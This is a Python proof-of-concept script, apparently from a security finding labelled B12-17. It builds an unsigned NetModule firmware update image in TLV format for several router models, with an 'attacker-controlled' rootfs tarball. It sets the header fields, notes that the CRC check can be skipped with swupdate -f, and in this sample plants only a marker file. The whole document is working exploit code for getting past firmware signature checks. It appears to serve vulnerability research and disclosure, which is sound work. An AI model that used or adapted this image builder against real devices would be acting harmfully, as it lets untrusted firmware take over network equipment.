#!/usr/bin/env python3
"""Build a minimal UNSIGNED NetModule TLV update image (no manifest, no certs, no signature).

Usage: python3 -I make_unsigned.py <out.img> [--crc 0xbf1966f8]

TLV = [u32 big-endian tag][u32 big-endian length][data], as in the vendor image.
The HEADER CRC (tag 0xFFF) is the CRC-32 of the header bytes that precede the CRC value
(with the default metadata below the vendor swupdate reports "must be 0xbf1966f8");
the value is irrelevant when swupdate is run with -f, which only logs a mismatch.
"""
import io, struct, sys, tarfile


def tlv(tag, data):
    return struct.pack(">II", tag, len(data)) + data


def main():
    out = sys.argv[1]
    crc = 0xBF1966F8
    if "--crc" in sys.argv:
        crc = int(sys.argv[sys.argv.index("--crc") + 1], 0)
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.USTAR_FORMAT) as tf:
        data = b"B12-17 PoC: unsigned attacker-controlled rootfs payload\n"
        info = tarfile.TarInfo("etc/poc-marker")
        info.size = len(data)
        info.mode = 0o644
        info.mtime = 0
        tf.addfile(info, io.BytesIO(data))
    rootfs = buf.getvalue()
    img = b""
    img += tlv(0x102, b"NETBOLT")                    # FAMILY
    for model in (b"3701.FFFF", b"3711.FFFF", b"3800.FFFF"):
        img += tlv(0x103, model)                     # MODEL
    img += tlv(0x100, struct.pack(">I", 0))          # MIN LOADER
    img += tlv(0x101, struct.pack(">I", 1))          # MIN UPDATE
    img += tlv(0x1, b"5.0.0")                        # RELEASE
    img += tlv(0x2, b"104")                          # BUILD
    img += tlv(0x3, b"20260731083109")               # RDATE
    img += tlv(0x104, b"NETBOLT")                    # PROFILE
    img += tlv(0x5, b"5.0.0.100")                    # UBOOT VERSION
    img += tlv(0x7, b"5.0.0.100")                    # LOGIC VERSION
    img += tlv(0xFFF, struct.pack(">I", crc))        # HEADER CRC
    img += tlv(0x1000, rootfs)                       # ROOTFS IMAGE (attacker tar.gz)
    img += tlv(0xFFFFFFFF, struct.pack(">I", 0))     # IMAGE CRC / end marker
    with open(out, "wb") as w:
        w.write(img)
    print("wrote", out, len(img), "bytes; rootfs payload", len(rootfs), "bytes; header crc 0x%08x" % crc)


if __name__ == "__main__":
    main()
